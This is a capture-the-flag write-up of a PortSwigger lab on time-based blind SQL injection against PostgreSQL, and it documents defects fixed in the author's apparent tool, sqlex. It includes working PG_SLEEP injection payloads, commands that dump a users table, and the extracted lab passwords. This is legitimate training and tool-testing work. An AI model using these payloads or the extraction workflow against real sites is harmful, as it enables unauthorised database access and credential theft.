# LAB-28 — PortSwigger Web Security Academy, blind SQL injection with time delays and information retrieval

**Target** `https://0acc0038047aaa8480014ed6003700d8.web-security-academy.net/`, `Cookie: TrackingId=…`
**Lab** "Blind SQL injection with time delays and information retrieval"
**Objective** — "The results of the SQL query are not returned, and the application does
not respond any differently based on whether the query returns any rows or causes an error.
However, since the query is executed synchronously, it is possible to trigger conditional
time delays to infer information. The database contains a different table called `users`,
with columns called `username` and `password`. You need to exploit the blind SQL injection
vulnerability to find out the password of the `administrator` user. To solve the lab, log
in as the `administrator` user."
Backend: **PostgreSQL**.
**Transcript** [`../transcripts/LAB-28-portswigger-time-retrieval.txt`](../transcripts/LAB-28-portswigger-time-retrieval.txt)
**Instance** ephemeral.

[LAB-27](LAB-27.md) is this lab's first half: same cookie, same channel, and the solve
condition is a single ten-second delay. This one has to *read* through that channel — three
rows, two columns, one sleep per comparison — which is where a time vector stops being a
detection trick and starts being an extraction technique with a cost model.

It is also the lab that verifies LAB-27's character-confirmation fix end to end, since
LAB-27's own instance expired before the fixed build could be re-run against it.

Two new defects came out of it, neither in the injection logic: `--dump` without `-D` did
nothing and said nothing, and a 25-minute extraction printed no output at all while it ran.

## The injection point

Identical to LAB-27, and equally featureless. Every response is the same page whatever the
cookie contains — same status, same size, same body. No rows signal, no error text, no
`Welcome back` string to anchor on. The only observable is how long the response takes.

```
$ for c in "X1WrBoY4keKuZYsg" "X1WrBoY4keKuZYsg'" "X1WrBoY4keKuZYsg' AND '1'='2"; do
    curl -sk -o /dev/null -w 'code=%{http_code} size=%{size_download} t=%{time_total}\n' \
         "$B/" -H "Cookie: TrackingId=$c"
  done
code=200 size=14597 t=0.928766
code=200 size=14597 t=0.575080
code=200 size=14597 t=0.576956
```

(Captured after the solve, so the size includes the "solved" banner; the three responses
are identical to each other, which is the point.)

## Detection

```sh
sqlex -u "https://…/" --cookie "TrackingId=X1WrBoY4keKuZYsg" -t T -b \
      --flush-session --time-sec 5 --threads 1
```

```
[INFO] testing 'COOKIE' parameter 'TrackingId'
[SUCCESS] 'TrackingId' is vulnerable
  Backend  : PostgreSQL
  Technique: time-based blind
  Title    : PostgreSQL > 8.1 AND time-based blind (comment)
  Payload  : ' AND 4564=(SELECT 4564 FROM PG_SLEEP(5))--
  Evidence : baseline mean=0.60s stddev=0.01s max=0.61s threshold=4.36s; sleep(0) avg 0.55s,
             sleep(5) avg 5.56s, sleep(10) 10.61s — delay scales with the injected value

[STATS] 118 requests in 97.9s
```

The baseline is the important number and it is *not* the one from LAB-27. This instance
answers in 0.60 s with 0.01 s of jitter; LAB-27's answered in 1.41 s with 0.46 s. That
difference is what makes the rest of the run affordable — see "Sizing the sleep" below.

## Defect 29 — `--dump` without `-D` did nothing, and said so nowhere

First attempt at reading the table:

```sh
sqlex -u "https://…/" --cookie "TrackingId=…" -t T -b --time-sec 2 --threads 1 \
      -T users -C username,password --count --dump
```

```
[SUCCESS] 'TrackingId' is vulnerable
  …
[STATS] 5 requests in 8.0s
```

No rows. No count. No error. Exit status 0. Five requests is the session replaying the
finding — the enumeration never happened, because every enumeration block in the engine is
gated on `cfg.DB != ""` and `-D` had not been passed. The output is indistinguishable from
a target that genuinely had nothing to give, which is the worst way to fail.

The database is not something the operator should have to supply: the connection is already
on one. sqlex now resolves it and says which one it picked:

```
[INFO] no -D given, using current database 'public'
[INFO] table 'public.users' has 3 entries
```

and if that lookup fails it says *that*, instead of falling through in silence.

## The run that solved it

```sh
sqlex -u "https://…/" --cookie "TrackingId=X1WrBoY4keKuZYsg" -t T -b \
      --time-sec 2 --threads 1 -D public -T users -C username,password --count --dump
```

```
[INFO] table 'public.users' has 3 entries

[INFO] dumping table 'public.users' (3 rows)

+---------------+----------------------+
| username      | password             |
+---------------+----------------------+
| administrator | kt9b0kfbuk9eu2e1amj2 |
| carlos        | 371l7ddx8bo6mozi8dg6 |
| wiener        | 0r7abwknqyca83enedka |
+---------------+----------------------+
[INFO] data saved to CSV under session directory

[STATS] 793 requests in 1502.9s
```

Login:

```
POST /login  username=administrator&password=kt9b0kfbuk9eu2e1amj2
HTTP/2 302
location: /my-account?id=administrator
```

`/my-account?id=administrator` returns "Your username is: administrator", and the lab
homepage carries `widgetcontainer-lab-status is-solved` with "Congratulations, you solved
the lab".

## Ground truth

The dump was cross-checked with a payload shape sqlex does not use — a whole-string
equality test rather than the per-character `SUBSTR`/comparison walk, so a systematic error
in the walk could not reproduce itself:

```sh
' AND (SELECT CASE WHEN (SELECT password FROM users WHERE username='administrator')
       ='<value>' THEN PG_SLEEP(5) ELSE PG_SLEEP(0) END) IS NOT NULL--
```

| Value tested | Response time |
| --- | --- |
| `kt9b0kfbuk9eu2e1amj2` (dumped) | **5.61 s** |
| `kt9b0kfbuk9eu2e1amjX` (one character altered) | 0.65 s |

The delayed answer is the true one, and a single wrong character kills it. The dumped value
is the password — which the 302 to `/my-account?id=administrator` had already settled.

## Sizing the sleep, and why it is the whole cost model

Detection printed `baseline mean=0.60s stddev=0.01s`. Against 0.01 s of jitter a 2-second
sleep is not a marginal call — it is two orders of magnitude clear of the noise — so the
dump ran at `--time-sec 2` rather than the default 5. That choice is most of the run's wall time:

- 793 requests at `--time-sec 2` took 1502.9 s (25 minutes, ~1.9 s/request).
- The same 793 requests at `--time-sec 5` would have spent an extra ~3 s on every probe
  that answers "true" — roughly half of them — i.e. about 20 minutes more.

The rule that comes out of it: **read the baseline off detection, then pick the smallest
sleep that clears it by a wide margin.** On LAB-27's instance (1.41 s mean, 0.46 s stddev)
the same choice would have been reckless; here it was free.

`--threads 1` is not a performance choice — see LAB-27's defect 27. This target serialises
sleeping queries, so concurrent probes inflate each other's timings and produce confidently
wrong data.

## What this lab verified about LAB-27's fix

LAB-27 ended with `CURRENT_SCHEMA()` mis-read as `publtc` and a fix — an equality probe
after every character a time-based search returns — that could not be re-run against the
expired instance. Here it ran on a live target for 85 characters of credential data:

- `current database` resolved to `public`, correctly, on the run that exercised the new
  `-D` fallback (64 requests, 123.3 s).
- All six values in the dump (three usernames, three passwords) came back with no
  `could not be confirmed` warning, and the administrator password matched the independent
  equality test above exactly.

One extra request per character, and the class of silent corruption that produced `publtc`
does not survive it.

## Defect 30 — 25 minutes of nothing

The dump above ran for 1502.9 s and printed, during all of it, exactly the `[SUCCESS]`
block and then nothing. Progress could only be recovered by opening the session database
by hand:

```sh
$ sqlite3 ~/.sqlex/<host>/<hash>/session.sqlite "select * from storage;"
3|kt9b0kfbuk9eu2e1amj2|20|dump_public_users_password_0
5|371l7dd|20|dump_public_users_password_1
```

On the boolean and error channels this never mattered — a value resolves in seconds. On a
time channel a working run and a hung one look identical for half an hour. Sequential
extraction now narrates itself:

```
[INFO] current_db: publi (5/6)
[INFO] current_db: public (6/6)
```

redrawn in place on a terminal, and printed once per finished value when the output is
redirected to a file.

## Cost

| Step | Requests | Wall time |
| --- | --- | --- |
| Detection (`--time-sec 5`) | 118 | 97.9 s |
| `--count` + full table dump (`--time-sec 2`) | 793 | 1502.9 s |
| `-T users --count` with no `-D` (fallback verification) | 64 | 123.3 s |

For comparison, [LAB-26](LAB-26.md) read the same shape of table through visible DBMS
errors in **11 requests and 12.1 seconds**. Same data, same tool, two channels: 12 seconds
versus 25 minutes. That ratio is the argument for trying `-t E` and `-t B` before `-t T`,
and for naming exactly the columns you need with `-C` when the clock is all you have.

## What this lab did *not* need

No `--dbms`, no `--prefix`/`--suffix`, no `--level`, no tampering, no `--string`/`--code`
anchors, no `--max-payload-len`. The tracking cookie was passed through with its real
value. The only two hints were `-t T` (skip the boolean phase that cannot work here) and
`--time-sec 2` (a number read off the printed baseline).
